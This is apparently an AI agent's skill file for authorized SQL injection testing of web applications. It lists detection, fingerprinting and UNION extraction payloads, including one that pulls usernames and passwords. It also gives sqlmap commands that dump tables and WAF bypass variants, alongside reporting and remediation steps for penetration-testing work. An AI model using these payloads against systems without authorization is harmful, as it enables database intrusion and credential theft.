---
name: sql-injection
description: "Invoke this skill when the task is authorized testing of SQL injection in web applications: parameter identification, error/boolean/time-based/UNION detection, database fingerprinting, data extraction, sqlmap usage, WAF bypass techniques, and verification and reporting."
---

<!-- Ported from AntiFox (AGPL-3.0), skills/sql-injection-testing -->

# SQL Injection Testing Skill

## Overview

SQL injection is a common and dangerous web application vulnerability. This skill provides systematic SQL injection testing methods, detection techniques, and exploitation strategies.

## Testing Methodology

### 1. Parameter Identification
- Identify all user input points: URL parameters, POST data, HTTP headers, cookies, etc.
- Focus on parameters such as id, search, filter, sort
- Use Burp Suite or a similar tool to intercept and modify requests

### 2. Basic Detection
- Single quote test: `'` - check whether a SQL error appears
- Boolean-based blind: `' AND '1'='1` vs `' AND '1'='2`
- Time-based blind: `' AND SLEEP(5)--`
- UNION query: `' UNION SELECT NULL--`

### 3. Database Fingerprinting
- MySQL: `' AND @@version LIKE '%mysql%'--`
- PostgreSQL: `' AND version() LIKE '%PostgreSQL%'--`
- MSSQL: `' AND @@version LIKE '%Microsoft%'--`
- Oracle: `' AND (SELECT banner FROM v$version WHERE rownum=1) LIKE '%Oracle%'--`

### 4. Information Extraction
- Database name: `' UNION SELECT database()--`
- Table names: `' UNION SELECT table_name FROM information_schema.tables--`
- Column names: `' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--`
- Data extraction: `' UNION SELECT username,password FROM users--`

## Tool Usage

### sqlmap
```bash
# Basic scan
sqlmap -u "http://target.com/page?id=1"

# Specify parameter
sqlmap -u "http://target.com/page" --data="id=1" --method=POST

# Specify database type
sqlmap -u "http://target.com/page?id=1" --dbms=mysql

# List databases
sqlmap -u "http://target.com/page?id=1" --dbs

# Get tables
sqlmap -u "http://target.com/page?id=1" -D database_name --tables

# Get data
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --dump
```

### Manual Testing
- Use the Repeater module in Burp Suite
- Use the browser developer tools
- Write Python scripts to automate testing

## Bypass Techniques

### WAF Bypass
- Encoding bypass: URL encoding, Unicode encoding, hex encoding
- Comment bypass: `/**/`, `--`, `#`
- Mixed case: `SeLeCt`, `UnIoN`
- Whitespace substitution: `/**/`, `+`, `%09` (Tab), `%0A` (newline)

### Examples
```
Original: ' UNION SELECT NULL--
Bypass 1: '/**/UNION/**/SELECT/**/NULL--
Bypass 2: '%55nion%20select%20null--
Bypass 3: '/*!UNION*//*!SELECT*/null--
```

## Verification and Reporting

### Verification Steps
1. Confirm that SQL statements can be executed
2. Extract database information to verify
3. Assess the scope of impact (data disclosure, privilege escalation, etc.)
4. Record the complete PoC (request/response)
5. Record the confirmed vulnerability with the `report_finding` tool (the platform's only entry point for findings): location, type, severity, reproduction steps/PoC, and remediation.

### Reporting Points
- Vulnerability location and parameter
- Affected data and systems
- Complete exploitation steps
- Remediation advice (parameterized queries, input validation, etc.)

## Notes

- Test only in authorized testing environments
- Avoid damaging production data
- Use dangerous operations such as DROP and DELETE with caution
- Record all test steps so they can be reproduced
